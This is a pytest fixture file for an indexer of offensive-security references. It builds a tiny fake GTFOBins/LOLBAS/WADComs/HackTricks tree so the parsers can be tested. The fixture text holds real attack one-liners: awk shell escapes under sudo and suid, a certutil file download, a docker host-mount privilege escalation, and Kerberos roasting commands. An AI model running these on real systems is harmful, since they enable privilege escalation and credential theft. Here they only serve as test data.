"""Shared fixtures: put the repo root on sys.path and build a tiny source tree
that exercises every parser without the ~440 MB of real upstream clones."""
from __future__ import annotations

import sys
import textwrap
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

import adkit  # noqa: E402


def write(path: Path, text: str) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(textwrap.dedent(text).lstrip("\n"), encoding="utf-8")
    return path


@pytest.fixture
def sources(tmp_path, monkeypatch):
    """A miniature `sources/` tree: one entry per source, real file layouts."""
    src = tmp_path / "sources"

    # GTFOBins: _data/functions.yml for MITRE ids, one page per binary
    write(src / "gtfobins" / "_data" / "functions.yml", """
        exec:
          mitre:
            - T1059
        shell:
          mitre:
            - T1059.004
    """)
    write(src / "gtfobins" / "_gtfobins" / "awk.md", """
        ---
        description: Text processing language.
        comment: pattern scanning and processing
        functions:
          shell:
            - code: |
                awk 'BEGIN {system("/bin/sh")}'
              contexts:
                sudo:
                  code: sudo awk 'BEGIN {system("/bin/sh")}'
                suid:
                  code: ./awk 'BEGIN {system("/bin/sh")}'
              comment: escapes to a shell
          exec:
            - code: |
                awk 'BEGIN {system("id")}'
        alias:
          - gawk
        ---
        Body text that is not parsed.
    """)

    # LOLBAS: yml/<Category>/<Name>.yml
    write(src / "lolbas" / "yml" / "Binaries" / "certutil.yml", """
        Name: Certutil.exe
        Description: Certificate utility.
        Commands:
          - Command: certutil.exe -urlcache -f http://10.10.10.1/a.exe a.exe
            Description: Download a file.
            Category: Download
            OperatingSystem: Windows 10, Windows 11
            MitreID: T1105
            Usecase: Download
            Privileges: User
        Full_Path:
          - Path: C:\\Windows\\System32\\certutil.exe
    """)

    # WADComs: _data facets + one recipe per file
    write(src / "wadcoms" / "_data" / "items.yml", """
        no_creds:
          label: No Creds
          description: Nothing yet.
        hash:
          label: Hash
          description: An NT hash.
    """)
    write(src / "wadcoms" / "_data" / "services.yml", """
        LDAP:
          label: LDAP
          description: Directory service.
    """)
    write(src / "wadcoms" / "_data" / "attack_types.yml", """
        Enumeration:
          label: Enumeration
          description: Discovery.
    """)
    write(src / "wadcoms" / "_wadcoms" / "GetNPUsers.md", """
        ---
        items:
          - no_creds
        services:
          - LDAP
        attack_types:
          - Enumeration
        OS:
          - Windows
        command: GetNPUsers.py test.local/ -dc-ip 10.10.10.1 -request
        references:
          - https://example.test/asrep
        ---
    """)

    # markdown sources: content dir differs per upstream project
    write(src / "hacktricks" / "src" / "linux-hardening" / "privilege-escalation"
          / "docker.md", """
        # Docker privesc

        Mount the host filesystem with a privileged container.

        ## Mount

        ```bash
        docker run -v /:/mnt --rm -it alpine chroot /mnt sh
        ```

        ```
        plain block, no language
        ```

        ```mermaid
        graph TD; A-->B;
        ```
    """)
    write(src / "payloads" / "Linux Privilege Escalation" / "README.md", """
        # Linux Privilege Escalation

        ## Sudo

        ```bash
        sudo -l
        ```
    """)
    write(src / "internal" / "docs" / "active-directory" / "kerberos.md", """
        # Kerberos abuse

        ## Kerberoasting

        ```bash
        GetUserSPNs.py test.local/user:pass -dc-ip 10.10.10.1 -request
        ```
    """)
    write(src / "hackerrecipes" / "docs" / "src" / "ad" / "kerberos.md", """
        # Kerberos

        ## Roasting

        ```bash
        GetNPUsers.py test.local/ -dc-ip 10.10.10.1 -request
        ```
    """)
    # cloned-but-not-indexed tooling
    write(src / "pkinit" / "gettgtpkinit.py", "print('tool')\n")

    monkeypatch.setattr(adkit, "SRC", src)
    monkeypatch.setattr(adkit, "DB", tmp_path / "data" / "adkit.db")
    monkeypatch.setattr(adkit, "CACHE_DIR", tmp_path / "data" / "cache")
    monkeypatch.setattr(adkit, "PLUGIN_DIR", tmp_path / "plugins")
    return src


@pytest.fixture
def indexed(sources, monkeypatch):
    """Build an index from the miniature tree, without touching the network."""
    monkeypatch.setattr(adkit, "ensure_sources", lambda refresh=False: None)
    adkit.build_index()
    conn = adkit.connect()
    yield conn
    conn.close()
